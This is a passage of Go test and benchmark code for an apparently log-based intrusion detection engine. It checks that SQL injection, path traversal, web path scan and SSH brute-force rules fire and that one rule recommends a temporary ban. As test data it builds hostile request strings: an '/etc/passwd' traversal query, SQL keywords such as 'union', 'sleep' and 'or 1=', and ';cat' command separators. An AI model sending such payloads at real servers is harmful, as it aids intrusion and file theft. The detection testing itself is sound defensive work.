		"text before the cut":  {"id=" + sqli + "&p=" + strings.Repeat(`\xff`, 4200), []string{"SQL injection"}},
		"file before the cut":  {"f=/etc/passwd&p=" + strings.Repeat(`\xff`, 4200), []string{"Path traversal"}},
		"a line that is short": {"id=" + sqli, []string{"SQL injection", "Web path scan"}},
	} {
		t.Run(name, func(t *testing.T) {
			s := newSentry(t)
			var got []string
			for i := range 25 {
				s.now = s.now.Add(time.Second)
				line := fmt.Sprintf(`%s - - [%s] "GET /a%d?%s HTTP/1.1" 404 5 "-" "x"`, attacker, s.now.Format("02/Jan/2006:15:04:05 -0700"), i, tc.query)
				r := &source.Record{Time: s.now, Text: line, Source: "test", Trust: source.TrustSystem}
				if len(line) > 16<<10 {
					r.Text, r.Cut = line[:16<<10], true
				}
				q := parse.Access(r)
				if q == nil {
					t.Fatal("not read")
				}
				for _, fd := range s.engine.Eval(s.now, s.now, fmt.Sprintf("00000000-0000-7000-8000-%012x", i), rules.FieldsOf(q.Event, q.Path, q.Query)) {
					if !slices.Contains(got, fd.Title) {
						got = append(got, fd.Title)
					}
				}
			}
			slices.Sort(got)
			if !slices.Equal(got, tc.want) {
				t.Errorf("got %q, want %q", got, tc.want)
			}
		})
	}
}

// Only this one recommends a ban, and only a short one. A page can make its
// visitor send any request, so no web rule does.
func TestPackResponses(t *testing.T) {
	s := newSentry(t)
	var got []string
	for _, l := range append(wrong(5, time.Second, "root"), many(20, time.Second, attacker, "GET", "/x%d", 404)...) {
		s.now = s.now.Add(l.after)
		f, at := s.fields(l)
		if f == nil {
			continue
		}
		for _, fd := range s.engine.Eval(s.now, at, "", f) {
			if fd.Response != nil {
				got = append(got, fmt.Sprintf("%s %s %s", fd.Title, fd.Response.Action, fd.Response.TTL))
			}
		}
	}
	if want := []string{"SSH brute force ACTION_BAN_TEMP 15m0s"}; !slices.Equal(got, want) {
		t.Errorf("got %q, want %q", got, want)
	}
}

func BenchmarkPack(b *testing.B) {
	// These have all the words that the cheap tests look for, and begin what the
	// expressions look for again and again, but never end it.
	const words = "select union sleep benchmark or || "
	hostile := strings.Repeat("x union/**/ or 1= not sleep ;cat a ' ", 16<<10/37)
	request := func(path, query string) rules.Fields {
		return rules.Fields{"class": "http_activity", "http.status": "404", "http.method": "GET", "http.path": path,
			"http.query": query, "src.ip": attacker, "http.user_agent": browser}
	}
	for _, tc := range []struct {
		name string
		f    rules.Fields
	}{
		{"request", request("/index.php/apps/files", "dir=/Photos&view=files&page=3")},
		{"16K, hostile", request("/"+hostile, words+hostile)},
		{"16K, path only", request("/"+strings.Repeat("../", 16<<10/3), "")},
		{"16K, spaces", request("/a", words+"x union"+strings.Repeat(" ", 16<<10))},
		{"16K, comments", request("/a", words+"x or"+strings.Repeat("/*", 8<<10))},
		{"16K, digits", request("/a", words+"x or "+strings.Repeat("1", 16<<10))},
		{"16K, quotes", request("/a", words+"x or "+strings.Repeat("' ", 8<<10))},
		{"16K, separators", request("/a", words+strings.Repeat(";`", 8<<10))},
		{"ssh", rules.Fields{"class": "authentication", "auth.service": "sshd", "auth.outcome": "failure", "src.ip": attacker, "user.name": "root"}},
	} {
		b.Run(tc.name, func(b *testing.B) {
			s := newSentry(b)
			if fd := s.engine.Eval(s.now, s.now, "", tc.f); len(fd) > 0 && !strings.Contains(tc.name, "path") {
				b.Fatalf("found %q, so the expressions did not read all", fd[0].Title)
			}
			b.ReportAllocs()
			for i := 0; b.Loop(); i++ {
				now := s.now.Add(time.Duration(i) * time.Millisecond)
				s.engine.Eval(now, now, "", tc.f)
			}
		})
	}
}
